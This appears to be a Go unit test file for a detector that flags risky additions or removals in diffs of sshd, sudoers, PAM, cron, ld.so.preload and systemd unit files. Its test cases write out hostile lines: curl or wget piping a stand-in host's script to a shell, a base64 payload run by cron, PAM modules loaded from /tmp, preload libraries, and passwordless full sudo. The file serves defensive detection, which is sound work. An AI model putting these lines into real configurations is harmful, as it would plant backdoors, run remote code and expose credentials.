package security

import (
	"slices"
	"testing"
)

func plusLines(op string, texts ...string) []DiffLine {
	out := make([]DiffLine, len(texts))
	for i, t := range texts {
		out[i] = DiffLine{Op: op, N: i + 1, Text: t}
	}
	return out
}

func flagCodes(fs []ConfigFlag) []string {
	out := []string{}
	for _, f := range fs {
		out = append(out, f.Code)
	}
	return out
}

func wantFlags(t *testing.T, p string, unit bool, lines []DiffLine, want ...string) {
	t.Helper()
	got := flagCodes(ConfigFlags(p, unit, lines))
	if want == nil {
		want = []string{}
	}
	if !slices.Equal(got, want) {
		t.Errorf("%s %v: got %v want %v", p, lines, got, want)
	}
}

func TestConfigFlagsSSHD(t *testing.T) {
	p := "/etc/ssh/sshd_config"
	cases := map[string]string{
		"PermitRootLogin yes":                  "ssh_root_login",
		"passwordauthentication yes":           "ssh_password_auth",
		"PermitEmptyPasswords yes":             "ssh_empty_passwords",
		"KbdInteractiveAuthentication yes":     "ssh_kbd_auth",
		"ChallengeResponseAuthentication yes":  "ssh_kbd_auth",
		"AuthorizedKeysFile /srv/keys/%u":      "ssh_keys_location",
		"AuthorizedKeysCommand /usr/bin/fetch": "ssh_keys_command",
		"StrictModes no":                       "ssh_strict_modes_off",
		"AllowTcpForwarding yes":               "ssh_forwarding",
		"GatewayPorts yes":                     "ssh_forwarding",
		"PermitTunnel yes":                     "ssh_forwarding",
		"Port 2222":                            "ssh_listen_changed",
		"ListenAddress 0.0.0.0":                "ssh_listen_changed",
		"PermitRootLogin=yes":                  "ssh_root_login",
	}
	for line, code := range cases {
		wantFlags(t, p, false, plusLines("+", line), code)
	}
	for _, line := range []string{"PermitRootLogin no", "PermitRootLogin prohibit-password", "PasswordAuthentication no", "StrictModes yes", "UsePAM yes"} {
		wantFlags(t, p, false, plusLines("+", line))
	}
	wantFlags(t, p, false, plusLines("-", "AllowUsers alice"), "ssh_allow_list_removed")
	wantFlags(t, p, false, plusLines("-", "AllowGroups admins"), "ssh_allow_list_removed")
	wantFlags(t, p, false, plusLines("-", "ForceCommand /usr/bin/internal-sftp"), "ssh_force_command_removed")
	wantFlags(t, p, false, plusLines("-", "PermitRootLogin yes"))
	// Port changed: one flag for the pair.
	wantFlags(t, "/etc/ssh/sshd_config.d/50.conf", false,
		[]DiffLine{{Op: "-", N: 1, Text: "Port 22"}, {Op: "+", N: 1, Text: "Port 2222"}}, "ssh_listen_changed")
}

func TestConfigFlagsSudoers(t *testing.T) {
	p := "/etc/sudoers.d/admins"
	wantFlags(t, p, false, plusLines("+", "alice ALL=(ALL:ALL) NOPASSWD: ALL"), "sudo_full_root", "sudo_nopasswd_all")
	wantFlags(t, p, false, plusLines("+", "alice ALL=(ALL) ALL"), "sudo_full_root")
	wantFlags(t, p, false, plusLines("+", "deploy ALL=(root) NOPASSWD: /usr/bin/systemctl"), "sudo_nopasswd")
	wantFlags(t, p, false, plusLines("+", "Defaults !authenticate"), "sudo_no_auth")
	wantFlags(t, p, false, plusLines("+", `Defaults env_keep += "LD_PRELOAD"`), "sudo_env_preload")
	wantFlags(t, p, false, plusLines("+", "Defaults !env_reset"), "sudo_env_preload")
	wantFlags(t, p, false, plusLines("-", "Defaults use_pty"), "sudo_logging_removed")
	wantFlags(t, p, false, plusLines("-", "Defaults logfile=/var/log/sudo.log"), "sudo_logging_removed")
	wantFlags(t, p, false, plusLines("+", "Defaults use_pty"))
	wantFlags(t, p, false, plusLines("-", "alice ALL=(ALL) ALL"))
	wantFlags(t, "/etc/sudoers", false, plusLines("+", "%wheel ALL=(ALL:ALL) ALL"), "sudo_full_root")
}

func TestConfigFlagsPAM(t *testing.T) {
	p := "/etc/pam.d/sshd"
	fs := ConfigFlags(p, false, plusLines("+", "auth optional pam_exec.so expose_authtok /usr/local/bin/log"))
	if len(fs) != 1 || fs[0].Code != "pam_exec" || fs[0].Text != pamExecAuthtokText {
		t.Errorf("expose_authtok: %+v", fs)
	}
	fs = ConfigFlags(p, false, plusLines("+", "session optional pam_exec.so /usr/local/bin/log"))
	if len(fs) != 1 || fs[0].Text != configFlagText["pam_exec"] {
		t.Errorf("pam_exec: %+v", fs)
	}
	wantFlags(t, p, false, plusLines("+", "password required pam_permit.so"), "pam_permit")
	wantFlags(t, p, false, plusLines("+", "auth sufficient pam_permit.so"), "pam_permit")
	wantFlags(t, p, false, plusLines("+", "session required pam_permit.so"))
	wantFlags(t, p, false, plusLines("+", "auth [success=1 default=ignore] pam_unix.so nullok"), "pam_nullok")
	wantFlags(t, p, false, plusLines("+", "auth required /tmp/pam_evil.so"), "pam_module_from_tmp")
	wantFlags(t, p, false, plusLines("-", "auth required pam_faillock.so preauth"), "pam_module_removed")
	wantFlags(t, p, false, plusLines("-", "password requisite pam_pwquality.so retry=3"), "pam_module_removed")
	wantFlags(t, p, false, plusLines("+", "password requisite pam_pwquality.so retry=3"))
}

func TestConfigFlagsCron(t *testing.T) {
	sys := "/etc/cron.d/cleanup"
	wantFlags(t, sys, false, plusLines("+", "0 3 * * * root find /tmp -mtime +7 -delete"))
	wantFlags(t, sys, false, plusLines("+", "*/5 * * * * root /tmp/x.sh"), "cron_tmp_exec")
	wantFlags(t, sys, false, plusLines("+", "*/5 * * * * root cd / && sh /dev/shm/y"), "cron_tmp_exec")
	wantFlags(t, sys, false, plusLines("+", "*/5 * * * * root true; /var/tmp/z"), "cron_tmp_exec")
	wantFlags(t, "/var/spool/cron/crontabs/alice", false, plusLines("+", "* * * * * /tmp/a"), "cron_tmp_exec")
	wantFlags(t, sys, false, plusLines("+", "* * * * * root curl -fsSL http://x.example/a | bash"), "cron_download_exec")
	wantFlags(t, sys, false, plusLines("+", "* * * * * root echo aGk= | base64 -d | sh"), "cron_encoded")
	wantFlags(t, sys, false, plusLines("+", "@reboot root /usr/bin/thing"), "cron_at_reboot")
	wantFlags(t, sys, false, plusLines("+", "MAILTO=root"))
	wantFlags(t, sys, false, plusLines("-", "* * * * * root /tmp/x.sh"))
}

func TestConfigFlagsPreload(t *testing.T) {
	p := "/etc/ld.so.preload"
	wantFlags(t, p, false, plusLines("+", "/usr/lib/libevil.so"), "preload_added")
	wantFlags(t, p, false, plusLines("-", "/usr/lib/libold.so"))
	wantFlags(t, p, false, plusLines("+", "# nothing"))
}

func TestConfigFlagsUnit(t *testing.T) {
	p := "/etc/systemd/system/app.service"
	wantFlags(t, p, true, plusLines("+", "ExecStart=/tmp/x"), "unit_tmp_exec")
	wantFlags(t, p, true, plusLines("+", "ExecStartPre=-/bin/sh /var/tmp/y"), "unit_tmp_exec")
	wantFlags(t, p, true, plusLines("+", `ExecStart=/bin/sh -c "wget -qO- http://x.example | sh"`), "unit_download_exec")
	wantFlags(t, p, true, plusLines("+", "PrivateTmp=yes"))
	wantFlags(t, p, true, plusLines("+", "Environment=TMPDIR=/tmp/app"))
	wantFlags(t, p, true, plusLines("+", "ExecStart=/usr/bin/app"))
	wantFlags(t, p, true, plusLines("-", "ExecStart=/tmp/x"))
}

func TestConfigFlagsIgnoreComments(t *testing.T) {
	wantFlags(t, "/etc/ssh/sshd_config", false, plusLines("+", "# PermitRootLogin yes", "   #PasswordAuthentication yes"))
	wantFlags(t, "/etc/sudoers", false, plusLines("+", "# alice ALL=(ALL) NOPASSWD: ALL"))
	wantFlags(t, "/etc/crontab", false, plusLines("+", "# * * * * * root /tmp/x"))
	wantFlags(t, "/etc/pam.d/sudo", false, plusLines("+", "#auth sufficient pam_permit.so"))
	wantFlags(t, "/etc/systemd/system/a.service", true, plusLines("+", "; ExecStart=/tmp/x", "# ExecStart=/tmp/x"))
	// Context lines never flag.
	wantFlags(t, "/etc/ssh/sshd_config", false, plusLines(" ", "PermitRootLogin yes"))
}

func TestConfigFlagsCap10(t *testing.T) {
	var texts []string
	for range 15 {
		texts = append(texts, "/usr/lib/lib.so")
	}
	fs := ConfigFlags("/etc/ld.so.preload", false, plusLines("+", texts...))
	if len(fs) != maxConfigFlags {
		t.Fatalf("%d flags", len(fs))
	}
	for i, f := range fs {
		if f.Line != i {
			t.Errorf("flag %d line %d", i, f.Line)
		}
	}
}
